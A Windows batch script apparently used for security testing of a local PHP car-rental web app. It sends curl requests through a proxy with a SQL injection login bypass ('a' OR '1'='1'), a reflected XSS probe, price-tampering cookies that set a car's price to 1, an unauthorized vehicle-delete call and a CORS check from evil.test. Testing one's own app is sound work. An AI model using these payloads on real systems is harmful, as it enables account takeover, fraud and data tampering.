@echo off
setlocal enabledelayedexpansion
set "B=http://localhost/Gr.46-Rent-a-car-Luxury/Projekti(php)"
set "PX=-x http://127.0.0.1:8080"
set "OUT=%~dp0out"
if not exist "%OUT%" mkdir "%OUT%"
cd /d "%~dp0"

curl -s %PX% -o "%OUT%\reg_A.txt" -i -d "emri=Anita&mbiemri=Berisha&email=userA@test.com&password=Test1234&confirmPassword=Test1234&telefoni=+38344000001&qyteti=Prishtina" "%B%/Regjistrohu.php"
curl -s %PX% -o "%OUT%\reg_B.txt" -i -d "emri=Andi&mbiemri=Lila&email=userB@test.com&password=Test1234&confirmPassword=Test1234&telefoni=+38344000002&qyteti=Prishtina" "%B%/Regjistrohu.php"

curl -s %PX% -o "%OUT%\login_A.txt" -i -c "%OUT%\jarA.txt" -d "email=userA@test.com&password=Test1234" "%B%/Kyqu.php"
curl -s %PX% -o "%OUT%\login_B.txt" -i -c "%OUT%\jarB.txt" -d "email=userB@test.com&password=Test1234" "%B%/Kyqu.php"

curl -s %PX% -o "%OUT%\dates_A.txt" -i -b "%OUT%\jarA.txt" -c "%OUT%\jarA.txt" -d "lokacioni_pranimit=PRN&lokacioni_dorezimit=PRN&data_pranimit=2026-12-20&ora_pranimit=10:00&data_dorezimit=2026-12-23&ora_dorezimit=10:00" "%B%/index.php"

curl -s %PX% -o "%OUT%\konfirmo_hacked.txt" -i -b "%OUT%\jarA.txt" -b "makina_cmimi=1;makina_vetura_id=11;makina_fundit=Lamborghini" "%B%/KonfirmoRezervimin.php"
curl -s %PX% -o "%OUT%\konfirmo_legit.txt" -i -b "%OUT%\jarA.txt" -b "makina_cmimi=1499;makina_vetura_id=11;makina_fundit=Lamborghini" "%B%/KonfirmoRezervimin.php"

curl -s %PX% -o "%OUT%\profili_A.txt" -i -b "%OUT%\jarA.txt" "%B%/profili.php"
curl -s %PX% -o "%OUT%\profili_B.txt" -i -b "%OUT%\jarB.txt" "%B%/profili.php"

curl -s %PX% -o "%OUT%\vehaction_user.txt" -i -b "%OUT%\jarA.txt" -d "action=delete&id=1" "%B%/ajax/vehicle_action.php"

curl -s %PX% -o "%OUT%\xss.txt" -i -b "%OUT%\jarA.txt" "%B%/Rezervo.php?sort=test123%%22%%3E%%3Cb%%3Ex%%3C/b%%3E&kat="

curl -s %PX% -o "%OUT%\sqli_login.txt" -i -d "email=admin@gmail.com'--+-&password=anything" "%B%/Kyqu.php"
curl -s %PX% -o "%OUT%\sqli_or.txt" -i -d "email=a' OR '1'='1&password=x" "%B%/Kyqu.php"

curl -s %PX% -o "%OUT%\headers_root.txt" -i "%B%/index.php"
curl -s %PX% -o "%OUT%\cors.txt" -i -H "Origin: http://evil.test" -b "%OUT%\jarA.txt" "%B%/profili.php"

curl -s -o "%OUT%\login_set_cookie.txt" -i -D "%OUT%\login_headers.txt" -d "email=userA@test.com&password=Test1234" "%B%/Kyqu.php"

echo DONE > "%OUT%\DONE.txt"
